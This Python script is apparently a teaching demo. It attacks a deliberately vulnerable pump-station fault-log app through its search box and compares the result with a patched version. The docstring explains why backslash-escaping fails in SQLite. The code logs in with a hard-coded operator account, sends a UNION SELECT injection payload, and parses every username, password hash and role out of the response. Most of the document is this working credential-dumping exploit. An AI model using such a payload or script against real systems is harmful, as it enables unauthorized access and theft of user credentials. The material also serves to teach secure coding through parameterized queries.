"""
Demo exploit for Vulnerability 1.2 - SQL Injection via manual escaping
instead of parameterization.

Target: the fault-log search box on /faults (GET parameter "q").

How the bug works:
    The vulnerable app "sanitizes" the search term like this:
        escaped = search_term.replace("'", "\\'")
    then drops it straight into an f-string SQL query. The developer
    assumed a backslash in front of a quote neutralizes it (true for
    MySQL in some configurations) - but SQLite does NOT treat backslash
    as a string-escape character at all. So the single quote in our
    payload still closes the string literal, and everything after it is
    executed as real SQL.

What this script does:
    1. Logs in as a normal, low-privilege operator account.
    2. Uses the search box to run a UNION SELECT that pulls every
       username + password hash out of the `users` table, disguised as
       fault_code/description columns.
    3. Prints what it found.

Run it against the VULNERABLE app (default port 5000) - it will work.
Run it against the PATCHED app (default port 5001) - it will find
nothing, because the patched version uses a parameterized query, so the
quote in our payload is treated as a literal character, not SQL syntax.

Usage:
    python3 sqli_fault_search_attack.py                 # targets vulnerable app on :5000
    python3 sqli_fault_search_attack.py --port 5001      # try it against the patched app instead
"""
import argparse
import re
import requests

LOGIN_USER = "operator1"
LOGIN_PASS = "Operator!2026"

# The actual SQL injection payload. The leading quote breaks out of the
# LIKE '%...%' string; UNION SELECT then appends rows from a completely
# different table (users) with column aliases chosen so they land in the
# same positions as pump_fault_logs' columns (id, fault_code, description,
# severity, timestamp, acknowledged, acknowledged_by, acknowledged_at,
# attachment_path) - 9 columns total, so the UNION must supply 9 too.
PAYLOAD = (
    "xyz' UNION SELECT id, username, password_hash, role, created_at, "
    "0, NULL, NULL, NULL FROM users -- "
)


def run(base_url: str):
    s = requests.Session()

    print(f"[*] Logging in as {LOGIN_USER} (an ordinary operator account, no admin rights)...")
    r = s.post(f"{base_url}/login", data={"username": LOGIN_USER, "password": LOGIN_PASS})
    if "dashboard" not in r.url and r.status_code not in (200, 302):
        print("[!] Login failed - check the app is running and seeded.")
        return

    print("[*] Submitting SQL injection payload through the fault search box:")
    print(f"      q = {PAYLOAD!r}")
    r = s.get(f"{base_url}/faults", params={"q": PAYLOAD})

    # Pull out table rows that look like leaked credentials (username
    # followed by a long hex hash in the next cell).
    rows = re.findall(r"<td>([^<]+)</td>\s*<td>([0-9a-f]{40,})</td>\s*<td>(\w+)</td>", r.text)

    if rows:
        print("\n[+] LEAKED CREDENTIALS (should NOT be visible from a fault search box):")
        print(f"    {'username':<15} {'password_hash':<68} role")
        for username, pwd_hash, role in rows:
            print(f"    {username:<15} {pwd_hash:<68} {role}")
        print(f"\n[+] {len(rows)} account(s) leaked via SQL injection.")
    else:
        print("\n[-] No credentials leaked - this target appears to be patched "
              "(parameterized queries treat the payload as a literal string).")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="SQLi demo against the pump station fault search box")
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=5000, help="5000 = vulnerable app, 5001 = patched app")
    args = parser.parse_args()
    run(f"http://{args.host}:{args.port}")
